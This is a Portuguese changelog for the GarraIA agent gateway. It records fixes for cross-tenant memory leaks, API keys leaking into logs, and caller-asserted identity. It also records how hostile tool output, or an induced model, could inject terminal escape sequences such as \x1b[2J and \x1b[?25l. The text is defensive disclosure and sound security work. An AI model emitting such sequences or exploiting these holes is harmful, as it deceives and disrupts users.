  depois. So nao aparecia quando o `chat_session_manager` era `None`, que e o
  caminho de fallback.
- **A correcao e ter um lugar so.** `AppState::telegram_session_id` passa a ser
  a unica funcao que monta a chave, e os cinco pontos — tres de comando, dois de
  execucao — chamam ela. Duplicar a resolucao foi o que permitiu a divergencia.
- **Um teste varre o fonte** procurando `format!("telegram-{` fora do
  `state.rs`. E o unico jeito de pegar a proxima copia antes de ela divergir:
  um teste de comportamento so falharia depois de alguem reintroduzir o bug e
  alguem mais notar.
- O `user_id` continua sendo passado onde existe. Ele nao muda **qual** sessao
  e encontrada (a busca e por `chat_id`), mas define o dono no `upsert` de
  criacao — sem ele, um `/mode` antes da primeira mensagem criaria a sessao com
  dono `"anonymous"`.

- **O aviso de secret de auth ausente passa a ser acionavel (#925).** Ele dizia
  o que estava errado sem dizer se importava. Num gateway local single-user nao
  importa: console web, `/ws`, `/v1/chat/completions`, `mcp-server`, CLI e
  canais nao passam por `/auth/*`. Ja `/chat` (mobile, via `MobileAuth`, que
  resolve o secret por `AppState::jwt_signing_secret`), o TOTP e o workspace
  multi-tenant caem junto. A mensagem agora diz as duas coisas.

  Diz tambem o que **nao** e verdade: setar so `GARRAIA_JWT_SECRET` destrava
  nada, porque `AuthConfig::from_env` e all-or-nothing sobre quatro variaveis e
  o secret so e ligado depois que os dois pools Postgres passam no guard de
  role. Uma primeira versao desta mensagem prometia o contrario e teria mandado
  o operador para um beco sem saida; um teste agora fixa a honestidade.

  `/api/diagnostics` ja sugeria uma correcao para a mesma condicao, em outras
  palavras e sem o comando; as duas superficies passam a dizer a mesma coisa.
  Nenhum campo novo em `Finding` — o texto e anexado a `message`, e o prefixo
  `"none of GARRAIA_JWT_SECRET"` e preservado porque ha teste sobre ele.
- **`docs/auth-config.md` ganha a secao "Minimal local auth" (#925)** com as
  duas tabelas (o que fica de pe, o que cai) e a nota sobre a passphrase do
  cofre ser tambem o ultimo fallback do JWT — entao quem rodou o `garraia init`
  e escolheu o cofre pode ja ter um secret sem saber. `docs/index.md` nao
  linkava esse documento de lugar nenhum; passa a linkar.
- **`file_read`/`file_write` resolvem caminhos como o usuario espera (#923).**
  Nao era sandbox (producao roda com `allowed_directories: None`): nao havia
  expansao de `~`/`$HOME` em lugar nenhum, o `working_dir` da sessao era
  ignorado e o erro nao nomeava o caminho tentado — foi assim que o agente
  disse ao usuario que um arquivo existente "nao existia". Novos resolvers
  puros (`expand_home` + `resolve_tool_path`, com `PathOrigin` dizendo qual
  regra decidiu), e o erro agora carrega o caminho resolvido + o pedido +
  a dica. `..` continua rejeitado no input cru, antes de qualquer expansao.
- **Tools MCP nao congelam mais no snapshot do boot (#924).** A lista de
  tools do `AgentRuntime` era escrita uma vez no boot e congelava num `Arc`:
  servidor que conectasse depois (reconexao do health monitor, admin API)
  aparecia `connected` com N tools e o LLM nao conseguia chamar nenhuma —
  `garraia mcp call` funcionava, o que disfarcava o bug de capacidade como
  bug de contador. Agora `tools: RwLock<Vec<RegisteredTool>>` com
  `ToolSource` (`native` vs `mcp{server}`), sync a cada tick do health
  monitor, e `GET /api/mcp/tools` expoe o breakdown +
  `runtime_in_sync_with_manager` no `/api/mcp/health` para isso ser
  checavel de fora.
- **Continuidade de conversa no WS e no REST mobile (#922).** Dois bugs: o
  handler REST passava `&[]` como historico sob um comentario falso ("history
  already hydrated into runtime session" — o runtime nao guarda historico), e
  o `/ws` so retomava sessao durável com token *presente*, nao *verificado*
  (`token_verified` ≠ `token_ok`). O webchat passa a persistir e reenviar o
  `session_token`. Teste-guarda varre o fonte do handler para o `&[]` nao
  voltar.
- **`gateway.session_tokens_required: true` recusa o boot em vez de mentir
  (#945, achado de verificacao — sem issue).** `require_session_auth` era
  codigo morto (nunca ia a `.layer()`), entao o flag era no-op para HTTP —
  e tres documentos, incluindo o guia de hardening e o
  `config.hardened.example.yml` oficial, afirmavam o contrario. Quem seguiu
  o guia acreditava estar protegido e nao estava. Agora o boot falha alto
  nomeando a saida em uma linha, `config check` reporta Error, e os seis
  lugares que mentiam foram corrigidos (`gateway.api_key` protege so o
  `/ws`; docs dizem exatamente isso).
- **Telegram reconecta no boot em vez de emudecer para sempre (#946/#928).**
  `TelegramChannel::connect()` nao tinha retry: 5s de rede movel ruim na
  hora errada custavam o canal ate restart manual — enquanto o *polling* do
  teloxide ja reconectava para sempre (1s→64s). Falha de boot agora vira
  retry em background (exponencial 2s→cap 60s, a forma do OpenClaw), sem
  teto de tentativas de proposito, registrando o canal quando conectar.
  O resto do relato da #928 (strings de log do CPython, unit systemd
  `portao-despachante`) nao e deste repositorio — detalhe no PR e na issue.
- **Ancora #115 do ledger CodeQL reapontada (#932).** O shift de +54 linhas
  do #921 em `session_store.rs` moveu a linha ancorada; o fix reaponta linha
  e referencias internas sem tocar o `sink_snippet` (que o script proibe
  editar para "passar").

### Security

- **O caminho KNN do recall passa a respeitar tenant, sessao e continuidade
  (achado da verificacao da Trilha C — sem issue).** O indice sqlite-vec so
  conhece distancia; o fetch dos candidatos (`fetch_entries_by_ids`) fazia
  `WHERE id IN (...)` sem NENHUM dos filtros da query, enquanto o caminho SQL
  sempre filtrou. Com o vec ativo, um recall com `tenant_id` definido podia
  devolver memorias de outro tenant. O fetch agora reescopa os quatro filtros
  (tenant, sessao, continuidade e modelo) e ha teste garantindo que linha de
  outro tenant nunca volta pelo KNN.
- **Corpo de erro de provider de embeddings deixa de poder ir cru para o log
  (achado da auditoria deste lote).** Enquanto o runtime engolia esses erros
  com `.ok()`, o corpo da resposta HTTP nunca chegava a lugar nenhum; a
  correcao do #948 passou a loga-los, e corpo de erro nao e conteudo
  confiavel — a OpenAI ecoa de volta a chave que voce mandou quando ela esta
  errada, e um endpoint self-hosted pode devolver o request inteiro. Agora os
  tres providers sanitizam na origem: 401 e 403 perdem o corpo por completo
  (o status, que e o que o operador precisa, fica), e os demais sao truncados
  e tem tokens de formato conhecido raspados. Teste ponta a ponta contra um
  servidor que devolve 401 com a chave no corpo garante que ela nao aparece na
  mensagem de erro.
- **`/v1/chat/completions` para de derivar identidade do que o chamador
  escreve (#1012).** A rota e auth-free por desenho, como todo o `/api/*` — mas
  auth-free significa "nao exige credencial", e nao "aceita a identidade que o
  chamador afirmar". Ela aceitava as duas coisas que vem do proprio chamador:
  um `Authorization: Bearer` qualquer virava o `user_id` (o comentario no fonte
  dizia *"this allows custom API keys to identify users"*, o que nunca foi
  verdade — a rota nao verifica o token contra nada, entao equivalia a deixar
  o chamador escolher o proprio nome), e na ausencia dele o header `X-User-Id`
  era usado cru.
- **Severidade: latente, nao ativa.** Rastreado ate o fim, o `user_id` nao abria
  leitura de dado alheio — a carga de historico e chaveada por `session_id`. O
  impacto era **atribuicao falsa**: a sessao e o registro no banco ficavam sob
  uma identidade que ninguem provou. Vale fechar porque e a mesma forma do
  buraco que a #1010 fechou de proposito *antes* de ligar execucao nele.
- **Agora a identidade e a do dono da instalacao local, ou `None`.** `None` e a
  resposta honesta para instalacao sem dono: preenche-la com o header seria
  inventar um dono. O `garra-local` continua resolvendo o dono, com teste de
  nao-regressao. Um bearer que nao seja `garra-local` e ignorado, com apenas o
  fingerprint no log — nunca o token. E o **valor do dono tambem nao vai para o
  log**: a primeira versao desta correcao o logava em toda requisicao, o que
  era pior que o codigo vulneravel (que so o logava quando um `garra-local`
  era apresentado). No WhatsApp o dono e o proprio numero de telefone.
- **`AppState::continuity_key` perdeu o parametro que nunca usava.** Ele
  recebia `_user_id`, e dos quatorze chamadores **sete** passavam um id por
  pessoa literal (Telegram x2, Slack, WhatsApp, Discord, iMessage, e a
  `task.user_id` do A2A) — todos recebendo a mesma `bus:shared-global` de
  volta. O `_` era a unica coisa separando o leitor da conclusao errada de que
  a chave era escopada por pessoa. O parametro foi **removido** em vez de
  passar a ser honrado: honra-lo mudaria o significado de
  `memory.shared_continuity` para quem ja o ligou, e "shared" e o que a opcao
  promete. O barramento e global por desenho, e agora a assinatura diz isso.
- Postura da rota documentada em `docs/security/threat-model.md` §5.9.
- **`GET /api/modes/custom/{id}` deixa de ler o modo de qualquer usuario.** A
  consulta filtrava so por `id`, e a tabela tem `user_id` — entao o endpoint
  devolvia o `prompt_override` de outra pessoa. Hoje o buraco e inerte, porque
  todo modo e gravado sob a mesma identidade e o `/api/*` e auth-free por
  desenho (local-first, mono-usuario); mas o #986 faz a **execucao** passar a
  depender da resolucao de modo customizado, e ligar isso a uma busca sem escopo
  transformaria um buraco inerte em caminho ativo. O handler passa a usar
  `get_custom_mode_for_user`, a resolucao de execucao procura por nome dentro de
  `get_custom_modes(user_id)`, e o `user_id` fixo deixa de ser uma string
  repetida em quatro lugares para virar uma constante nomeada — de modo que quem
  trocar por identidade real troque num lugar so. Teste cross-user confirma que
  nem o `GET` por id, nem a listagem, nem o `select` alcancam o modo alheio.
- **`PATCH` e `DELETE /api/modes/custom/{id}` tambem passam a respeitar o dono.**
  A primeira versao deste trabalho deu escopo so ao `GET`, usando para a leitura
  um argumento que vale **mais** para a escrita: sobrescrever ou apagar o modo de
  outra pessoa e pior que le-lo. O escopo entra na clausula `WHERE` das duas
  consultas, e nao num filtro depois — um `UPDATE` que casa a linha alheia ja
  escreveu quando o filtro rodaria. Como o resto, hoje e inerte e existe para o
  dia em que houver identidade de verdade.
- O `format!` que monta a lista de colunas do `UPDATE` ganhou o comentario de
  auditoria que a regra absoluta 5 exige na sua propria excecao: os fragmentos
  sao literais Rust escritos no bloco, nenhum vem de request, e todo valor
  continua indo por `?`. Sem o comentario, a proxima pessoa a acrescentar coluna
  ali nao tem o sinal de alerta.
- **Saida de ferramenta nao injeta mais comando no terminal (#995).** O resumo
  do #937 redigia segredo e trocava quebra de linha por espaco, mas deixava
  passar `ESC` e os demais controles — e saida de ferramenta nao e conteudo
  confiavel: e o que o agente leu de um arquivo, baixou de uma pagina ou o que
  um comando escreveu. Um `README` de repositorio clonado conseguia limpar a
  tela de quem roda o `garra chat` com `\x1b[2J`, trocar o titulo da janela com
  OSC, ou reposicionar o cursor para sobrescrever linhas ja impressas, forjando
  texto que parece ter vindo do proprio Garra. O caso mais pontudo era
  `\x1b[?25l`: o projeto tem invariante explicita de que essa sequencia nao e
  emitida em lugar nenhum, para que nenhum caminho de saida deixe o terminal
  sem cursor — e saida de ferramenta a violava. Agora todo controle C0, C1 e
  DEL sai, no `garraia-agents`, junto da redacao de segredo e antes do
  truncamento (truncar antes deixaria meia sequencia passar, pela mesma razao
  que ja valia para segredo). A seguranca vem da regra por caractere, nao do
  reconhecimento de sequencia: sem `ESC`, `[2J` e texto inerte. O
  reconhecimento de CSI e OSC que existe serve so para legibilidade, porque
  saida colorida e comum e legitima e trocar so o `ESC` por marcador deixaria
  ruido na tela do caso normal. Vale para o resumo do input tambem — o
  `command` do bash tambem vem de fora.
- **O texto do modelo tambem para de injetar comando no terminal (#996).** O
  #995 fechou a superficie da ferramenta; esta e a irma. O `write_delta`
  escrevia o delta do modelo direto no terminal, entao um modelo induzido a
  emitir `\x1b[2J` limpava a tela de quem estava conversando, e `\x1b[?25l`
  deixava o terminal sem cursor — a mesma invariante do CLAUDE.md violada por
  outro caminho. Vale tambem para aviso, erro e dica, que carregam texto de
  fora (corpo de erro de provedor, por exemplo).
- **O filtro tem estado, e e isso que o distingue do #995.** Aquele recebe a
  saida da ferramenta inteira e decide olhando o texto todo. Este nao: o texto
  do modelo e streaming, e `\x1b` pode chegar num delta e `[2J` no seguinte —
  cada metade inofensiva isolada, e um filtro sem estado deixaria as duas
  passarem, com o terminal executando a concatenacao. Ha teste que varre
  **todos** os cortes possiveis de uma carga hostil, nao so um escolhido a
  dedo. O `finish` do turno limpa o pendente, senao um `ESC` no fim de uma
  resposta engoliria o primeiro caractere da proxima.
- **Cor do modelo fica bloqueada, e nao por conservadorismo.** A issue deixava
  em aberto se o modelo devia poder emitir cor de proposito, como algumas CLIs
  permitem. A resposta sai de um principio que o projeto ja tem escrito:
  respeitar `NO_COLOR`, non-TTY e saida redirecionada. Cor vinda do modelo
  passa por cima disso — ela nao sabe se o usuario pediu `NO_COLOR`, se a saida
  vai para um pipe, ou se o terminal e legado. Quem decide cor e o
  `TerminalRenderer`, olhando `Capabilities`; o modelo escreve texto.
- **Teto para sequencia sem terminador.** Um `ESC ]` solto engoliria a resposta
  inteira em silencio, porque OSC so termina em `BEL` ou `ESC \`. Com teto de
  128 caracteres, o pior caso e perder um trecho curto.

## [0.3.8] - 2026-09-04

Corrige uma falha de boot do gateway que deixou a `main` vermelha logo apos a
v0.3.7, e fecha a lacuna de verificacao que a issue #910 expos no pipeline de
release.

### Fixed
- **O boot do gateway nao baixa mais do npm no caminho critico (#916).**
  `McpPersistenceService::provision_filesystem_if_missing()` gravava, no
  primeiro start, uma entrada MCP com `command: "npx"` e
  `args: ["-y", "@modelcontextprotocol/server-filesystem", ...]`. O boot
  seguinte spawnava esse servidor, e o `-y` **baixa o pacote do npm na
  primeira execucao** — dentro do orcamento de start. Em runner de CI, com
  cache do npm frio, isso estourava os 35 s do passo "Start gateway" e
  derrubava quatro jobs de forma deterministica (o re-run falhou nos mesmos
  jobs e nos mesmos passos). Novo opt-out explicito
  `GARRAIA_DISABLE_MCP_AUTOPROVISION`, cobrindo os dois call sites
  (`server.rs` e `state.rs`).
- **Fixtures de teste deixam de ler o config dir real da maquina (#916).**
  `rest_v1_me.rs` e `router_smoke_test.rs` eram os dois unicos que subiam o
  gateway sem desviar `GARRAIA_CONFIG_DIR`, entao liam o `~/.config/garraia`
  do desenvolvedor e spawnavam os servidores MCP que estivessem la. O opt-out
  sozinho nao os salvava: ele impede *gravar* a entrada, nao *spawnar*
  servidores de um `mcp.json` que ja exista. Medido com o `mcp.json` poluido
  presente e o cache do npx frio, o `rest_v1_me` foi de 40,56 s em falha para
  0,27 s passando.
- **O fixture do `projects_test.rs` nao engole mais o erro de boot.** O
  `let _ = server.run()` descartava qualquer falha de start, e o laco de
  espera retornava em silencio ao esgotar o orcamento, empurrando a falha
  para um `ConnectionRefused` sem contexto la na frente.

### Added
- **Guarda de plataforma do asset Android no `release.yml`.** O pipeline
  checava se `garraia-android-aarch64` **existe**, nunca se ele **e** Android.
  Um binario glibc com o nome do asset Android passa no checksum — o arquivo e
  exatamente o que foi publicado — e morre no `exec` dentro do Termux, que e
  literalmente o relato da issue #910. Novo passo entre o empacotamento e o
  upload assere via `readelf` que o interpreter e `/system/bin/linker64` e que
  a machine e `AArch64`. Se disparar, o asset nao sobe e o `::error` de asset
  ausente ja existente avisa: publicar nenhum binario Android e melhor que
  publicar um glibc renomeado.
- **`SOUL.md` e `SOUL.EN.md` (#917).**

## [0.3.7] - 2026-09-03

Retorno de campo da Fase 0 do Garra Mobile: cinco issues (#909-#913) abertas
por um usuario rodando a v0.3.6 num Samsung A16 / Android 13 / Termux, com o
Garra em producao orquestrado por outro agente via MCP. Detalhes e rationale
no Amendment 2026-09-03 da
[ADR 0016](docs/adr/0016-mobile-termux-local-first.md).

### Fixed
- **Filhos MCP no Termux nao ficam mais orfaos (#913).**
  `apply_parent_death_signal` estava sob `#[cfg(target_os = "linux")]`, e em
  Rust `target_os = "android"` **nao** e coberto por isso — embora o bionic
  exponha o mesmo `prctl(PR_SET_PDEATHSIG)`. Na pratica, todo servidor MCP
  filho spawnado dentro do Termux sobrevivia a morte abrupta do gateway
  (`crates/garraia-agents/src/mcp/manager.rs`).
- **Servidores MCP npm/pip voltam a executar no Termux (#913).** No Android o
  exec de ELF resolve atraves do shim termux-exec; um host que spawna o
  gateway com ambiente filtrado (`env -i PATH=... HOME=...`) remove
  `LD_PRELOAD`, e a partir dai todo filho que e script npm/pip morre no
  shebang `/usr/bin/env node` — caminho que o Termux nao tem. O novo
  `termux_ld_preload` injeta o shim nos filhos sob `cfg(target_os =
  "android")`, sem nunca sobrescrever um `LD_PRELOAD` do config do servidor
  nem herdado do processo, e exigindo o shim de fato instalado
  (`pkg install termux-exec`).

### Added
- **Wrapper `garra-mcp-server` para hosts MCP externos (#909).** Quando um
  host spawna `garraia mcp-server` com ambiente filtrado, o exec falha
  **antes** de o processo existir — nenhuma correcao dentro do binario
  alcanca o caso. O `install.sh` passa a escrever
  `$PREFIX/bin/garra-mcp-server` no ramo Android: um wrapper que exporta o
  shim (quando instalado) e faz exec do CLI. Aponte o host para ele em vez de
  `garraia mcp-server`. Shebang com caminho absoluto do Termux de proposito —
  `/usr/bin/env` nao existe la. Arquivo novo e aditivo: nenhum asset de
  release e tocado.
- **Bloco Termux acionavel no `garra doctor` (#909/#911/#913).** Sete
  verificacoes com o passo seguinte de cada item que falta: trust store TLS em
  uso, `SSL_CERT_FILE` (cobrado apenas quando ha Postgres configurado,
  detectado por presenca de env var e nunca pelo valor), termux-exec,
  `LD_PRELOAD` herdado, wrapper MCP instalado e `$PREFIX/bin` no PATH. So
  aparece dentro do Termux e nao altera exit code — diagnostico nao e
  veredito.

### Changed
- **Job `android` no CI, e o alvo deixa de quebrar so na tag.** Ate aqui
  `aarch64-linux-android` era compilado apenas no `release.yml`, entao uma
  quebra do target so aparecia **depois** de a tag ser empurrada — foi assim
  que o bug do cargo-ndk 4.x (`-p` deixou de ser `--platform` e virou
  `--package`) derrubou o job android da v0.3.6. O job novo roda
  `cargo ndk check` em cada PR.
- **Guarda contra `rustls-platform-verifier` no grafo Android (#911).** Esse
  crate entra em panic fora da JVM (`Expect rustls-platform-verifier to be
  initialized`, `android.rs:90`), e num binario standalone do Termux nao
  existe Context Java nenhum. Hoje ele fica fora do grafo do `garra` por
  acidente feliz de features — o `reqwest 0.13` que o traz so ativa a feature
  `rustls` via `tauri-plugin-updater`, e `garraia-desktop` nunca e buildado
  para Android. Um bump que ative essa feature em qualquer ponto do grafo do
  CLI quebraria **todo** o HTTPS no Termux em runtime, silenciosamente; a
  guarda e o alarme. (Registrando o corolario: todo o HTTPS do `garra` usa
  webpki-roots compilados no binario, entao `SSL_CERT_FILE` nao afeta esse
  trafego — a excecao e TLS de Postgres, via `sqlx`/native-roots.)
- **Sonda de endpoints valida o frescor do `install.sh` servido (#910).** Dois
  modos de falha ja derrubaram a rota publica do instalador (HTML da home em
  HTTP 200; depois 404 puro). Este e o terceiro e o unico que passava em todas
  as guardas existentes: o endpoint existe, responde 200, tem shebang, parseia
  em `sh -n` — e esta velho. O `install-endpoints.yml` passou a checar um
  marcador de frescor no corpo servido.
- **Asset Android ausente virou `::error` no `release.yml`.** O job segue
  best-effort e a release nao aborta, mas a consequencia nao e "um download a
  menos": o `install.sh` resolve `garraia-android-aarch64` por nome exato,
  entao uma tag sem o asset quebra a instalacao no Termux por completo.
- **Documentacao Termux ponta a ponta (#912).** `docs/installation.md` — o doc
  canonico, para onde o README aponta — nao tinha uma unica mencao a Android
  ou Termux. Ganhou `### Android (Termux)` no Quick Install, a linha que
  faltava na tabela de assets, `### Build on Termux (fallback)` com o override
  de LTO (o `[profile.release]` usa `lto = true`, e num aparelho intermediario
  o linker e morto por OOM com um `Signal 9` pelado, sem nada apontando para
  memoria) e tres secoes de troubleshooting. `docs/mcp.md` e
  `docs/cli-mcp-server.md` cobrem as duas direcoes de MCP, que sao problemas
  distintos com correcoes distintas.

## [0.3.6] - 2026-09-02

### Added
- **Garra no Android (Termux) — Fase 0 do Garra Mobile Local
  ([ADR 0016](docs/adr/0016-mobile-termux-local-first.md)).** Novo asset
  best-effort `garraia-android-aarch64` (job `build-android-arm64` no
  `release.yml`, alvo bionic `aarch64-linux-android` via cargo-ndk — musl
  proibido no Android por quebrar DNS), branch Termux no `install.sh`
  (detecção por `$TERMUX_VERSION` ou `$PREFIX` *com.termux*; default
  `$PREFIX/bin`, sem sudo, skip do preflight glibc, notice sobre o phantom
  process killer e bateria; nada muda fora do Termux), braço
  `("android", "aarch64")` no `garra update` e suíte nova
  `tests/install_sh/detect_platform.sh` no job de shellcheck. Onboarding:
  `curl install.sh | bash` → `garraia doctor` → `garraia chat`.
- **`garra doctor` — diagnóstico da instalação numa passada.** Quatro
  seções (diretórios, config via `config check`, providers com fonte de
  credencial presence-only, daemon via pidfile+porta) com flags `--json` e
  `--strict` e exit codes sysexits 0/2/65, no padrão do `config check`.
  Probes TCP dos daemons locais keyless (ollama/llamacpp) passam pelo
  guard SSRF (`IpScope::AllowPrivate` — loopback/LAN liberados,
  link-local/CGNAT/multicast continuam bloqueados); probes são
  diagnóstico e nunca afetam o exit code.
- **Provider `llamacpp` keyless no CLI e no gateway.** `garra chat
  --provider llamacpp` / `garra ask` falam com um llama-server local
  (default `http://localhost:8080`, `--url` vence a config), `garraia
  config set-model --provider llamacpp` aceito sem credential, e o boot
  loop do gateway ganhou o braço espelhando ollama — `config check`
  continua truthful (lockstep `provider_key_env`).

## [0.3.5] - 2026-09-01

### Added
- **Garra Desktop para Linux (`.deb` + AppImage).** Novo job best-effort
  `build-linux-desktop` no `release.yml` (e gate de PR `build-linux-bundles`
  no `desktop.yml`) empacota o app desktop com o bundler do próprio Tauri via
  `scripts/build-desktop-linux.sh` — irmão do `build-installer.ps1`. Assets
  novos e **aditivos** (regra 15): `garraia-desktop-linux-x86_64.deb` e
  `garraia-desktop-linux-x86_64.AppImage`, ao lado dos pacotes da CLI. O deb
  declara `Provides/Conflicts/Replaces: garraia` porque instala o sidecar em
  `/usr/bin/garraia`, mesmo path do deb da CLI — instalar o desktop substitui
  o pacote da CLI mantendo o comando `garraia`. Antes não existia app desktop
  para Linux em release nenhuma: quem baixava o AppImage esperando o papagaio
  recebia a CLI de terminal. Ver `docs/installation.md` §"Garra Desktop on
  Linux" e o Amendment 2026-09-01 do ADR 0015.
- **Garra Chat Bar.** Nova barra de chat flutuante do Garra Desktop: nasce
  visível no topo central do monitor primário, arrastável pelo grip, e
  conversa com o Garra pela mesma sessão `parrot-desktop` do papagaio (um
  único fio de histórico, persistido em SQLite pelo gateway). Oculta/reaparece
  por ✕, Esc, item "Chat Bar" da bandeja ou `Ctrl+Space`; posição e
  visibilidade sobrevivem a restarts em `chat-bar.json` no diretório de
  config do app (persistência manual — o `tauri-plugin-window-state`
  restauraria também o tamanho e brigaria com o expand/collapse do painel).
  O painel de resposta expande a janela via comando Rust
  (`set_chat_bar_expanded`), então a webview não precisa da capability
  `core:window:allow-set-size`. Em Wayland (default do Ubuntu) o WM não
  honra always-on-top/skip-taskbar — a barra funciona como janela normal.

- **Streaming no `/ws/parrot`.** O gateway passa a emitir cada delta do LLM
  como um frame `{"type":"chunk","text":...}` (via
  `process_message_streaming_with_agent_config`), fechando com o
  `{"type":"response"}` completo — autoritativo, então cliente que perder
  chunks termina consistente. O papagaio e a chat bar já tinham o handler de
  `chunk` pronto (era código morto desde o início); agora ele anima de
  verdade. O loop drena os deltas concorrentemente ao task do agente (canal
  limitado — mesma lição do `stream_turn` do `garra chat`).

### Changed
- **`garraia-auth` migra para argon2 0.6 + pbkdf2 0.13 + password-hash 0.6.1**
  (GAR-669 slice 3, fecha o alerta Dependabot #430); PHC parsing do `build.rs`
  ajustado, sem mudança de formato de hash. *(Registrado retroativamente em
  2026-09-02.)*
- **Quick Chat evolui para a Chat Bar.** A janelinha centrada do `Ctrl+Space`
  (`quick-chat.html`/`quick_chat.rs`) foi substituída pela barra; o atalho e o
  item da bandeja agora alternam a barra. O cliente WebSocket que estava
  copiado-e-colado em `parrot.js` e `quick-chat.html` virou o compartilhado
  `ui/ws.js` (uma cópia a menos, e a terceira nunca nasceu).

### Fixed
- **CI e instaladores**: `install-endpoints.yml` sobrevive a `errexit` e imprime
  o código HTTP de cada sonda (#892); `tests/install_ps1/platform.ps1` em ASCII
  puro para o PSScriptAnalyzer; `set -euo pipefail` no `Get version` do
  `package-linux`. *(Registrado retroativamente em 2026-09-02.)*
- **O papagaio do Garra Desktop voltou a aparecer.** O sprite
  `crates/garraia-desktop/ui/assets/parrot-sprite.png` estava no `.gitignore`
  ("binário grande" — na verdade 32KB) e nenhum build de CI executava o
  `gen_sprite.py`, então todo instalador da v0.3.4 (MSI/NSIS) embarcava a
  janela do overlay 100% transparente: um retângulo invisível de 220x320 no
  canto inferior direito que ainda comia cliques. Instaladores antigos
  (v0.2.1) funcionavam porque eram gerados em máquina de dev que tinha o
  sprite. O PNG agora é commitado, o `.gitignore` documenta a regra nova e o
  `desktop.yml` ganhou o job `assert-ui-assets`: todo `assets/...`
  referenciado em `ui/` precisa existir em disco e o sprite precisa ser um
  PNG 1280x600 (byte-compare com regeneração foi rejeitado de propósito —
  a saída do zlib varia entre builds).
- **`overlay.rs` não derruba mais o app sem monitor.** `create_overlay`
  dava `panic!("No monitor found")` em sessão headless/RDP (violação da
  regra nº 4 do CLAUDE.md); agora cai para posição fixa `(100, 100)`.
- **READMEs da raiz ensinavam o nome errado do sidecar.** `README.md` e
  `README.pt-BR.md` mandavam stagear `binaries/garra-<triple>`, mas o
  `externalBin` é `binaries/garraia` — quem seguisse o doc construía um
  desktop cujo gateway nunca subia (o mesmo bug corrigido no app em #878).
- **`settings.html` sem versão fóssil nem controles mortos.** A página
  exibia `v0.2.0` hardcoded (quatro minors atrás) e os toggles de
  autostart/som nunca tiveram listener; a versão agora vem de
  `app.getVersion()` e os toggles saíram (autostart vive na bandeja).

- **`.deb` volta a carregar `LICENSE`/`README.md`.** O `packaging/nfpm.yaml`
  marcava os docs com `type: doc`, que é um tipo **exclusivo do RPM** no nfpm
  ("ignored by other packagers") — o `garraia-linux-*.deb` da v0.3.4 saiu só
  com `/usr/bin/garraia`, sem o aviso MIT que uma redistribuição deve
  carregar (o `.rpm` e os archives não foram afetados). Removido o
  `type: doc`: como arquivos comuns, `LICENSE`/`README.md` entram nos dois
  pacotes; o custo aceito é perder a marcação `%doc` no rpm. Vale a partir
  da próxima release.

## [0.3.4] - 2026-08-31

### Added
- **`garra agents setup|status|link|rollback|web`** (plan 0360): front-end do
  AgentDeck que provisiona GarraIA, OpenClaw, Hermes e Claude Code com um mesmo
  provedor+modelo; e **`POST /v1/messages`**, shim Anthropic-compatible no
  gateway para o Claude Code apontar para o Garra
  ([ADR 0014](docs/adr/0014-anthropic-messages-shim.md)). *(Registrado
  retroativamente em 2026-09-02.)*
- **`garra chat` ganha indicador de atividade** (spinner que nunca esconde o
  cursor, fallback ASCII) e `Ctrl+C` passa a cancelar o turno em vez de matar
  o processo (#884). *(Retroativo.)*
- **Interop Hermes ↔ Garra via MCP** (#859) e workflow
  `codeql-apply-dismissals.yml` (#871). *(Retroativo.)*
- **Instalador de uma linha para Windows.** Novo `install.ps1`, irmão do
  `install.sh` e em paridade de comportamento com ele:
  `irm https://garraia.org/install.ps1 | iex` detecta a plataforma, resolve a
  release, verifica o SHA-256 contra o `SHA256SUMS`, instala `garraia.exe` em
  `%LOCALAPPDATA%\Programs\GarraIA`, registra no PATH do usuário e encadeia
  `init` + `start` — sem exigir administrador. Antes, a instrução para Windows
  era "baixe o binário na página de releases", sem PATH nem verificação.
  Flags via `& ([scriptblock]::Create((irm ...))) -SkipSetup`, já que
  `irm | iex` não recebe argumentos; toda flag tem uma `GARRAIA_*`
  equivalente, e a env var setada pelo chamador vence a flag.
- **Archives em todas as plataformas.** Cada release passa a trazer
  `.tar.gz` (Linux/macOS) e `.zip` (Windows) contendo o binário com o nome
  simples `garraia`/`garraia.exe` mais `LICENSE` e `README.md`. **Aditivo**:
  os binários crus continuam publicados sem alteração, porque o
  `garra update` resolve assets por nome exato.
- **Instaladores desktop do Windows (MSI + NSIS) de volta ao pipeline.**
  Nenhum `.msi` era publicado desde a v0.2.1 — `scripts/build-installer.ps1`
  existia mas nenhum workflow o invocava. Agora há o job best-effort
  `build-windows-installer` no `release.yml` e o `desktop.yml`, que constrói o
  crate Tauri nos PRs que o tocam (a primeira cobertura de CI que esse crate
  já teve). Os instaladores **não são assinados** — o SmartScreen avisa.
- **Suítes de teste do `install.ps1`** em `tests/install_ps1/` (84 asserções)
  e o job `installer-powershell` no CI, com PSScriptAnalyzer bloqueante e
  matriz PowerShell 7 (Linux) + Windows PowerShell 5.1.
- **Pacotes Linux: `.deb`, `.rpm` e AppImage.** Novo job best-effort
  `package-linux` no `release.yml` empacota os binários já buildados em
  `garraia-linux-{x86_64,aarch64}.deb`/`.rpm` (nfpm 2.47.0, instala
  `/usr/bin/garraia`; o `.deb` declara `libc6 >= 2.35`) e
  `garraia-linux-x86_64.AppImage` (appimagetool 1.9.1) — ferramentas pinadas
  por versão + SHA-256 no workflow. Nomes de asset sem versão para URLs
  `/releases/latest/download/` estáveis; tudo aditivo aos binários crus
  (regra 15). Decisão de toolchain: ADR 0015.
- **Binário nativo Windows ARM64 (best-effort).** Novo job
  `build-windows-aarch64` (cross-compile `aarch64-pc-windows-msvc`) publica
  `garraia-windows-aarch64.exe` + `.zip`. O `garra update` ganha o mapeamento
  `(windows, aarch64)` — com o primeiro módulo de testes do `update.rs` — e o
  `install.ps1` passa a instalar o nativo em hosts ARM64 em vez do x86_64 sob
  emulação. Pinar `GARRAIA_VERSION < v0.3.4` em ARM64 agora dá 404: caveat
  documentado, mesmo precedente do install.sh em Apple Silicon pré-v0.2.1.
- **Suíte `tests/install_ps1/platform.ps1`** (mapeamento de arquitetura,
  WOW64, rejeição de 32-bit) e casos mixed novos nos `checksum_format` dos
  dois instaladores cobrindo `.deb`/`.rpm`/`.AppImage` — o nome cru continua
  selecionando só a própria linha do `SHA256SUMS` (invariante aditivo).

### Fixed
- **Sidecar do Garra Desktop nunca era encontrado.** `src/gateway.rs:14` chama
  `.sidecar("garraia")` enquanto o `tauri.conf.json` declarava
  `externalBin: ["binaries/garra"]`. Como o Tauri resolve o sidecar pelo
  basename do `externalBin`, o app instalava e **nunca subia o gateway**,
  registrando apenas "gateway sidecar not found" no stderr. O `desktop.yml`
  passa a asseverar que os dois nomes coincidem.
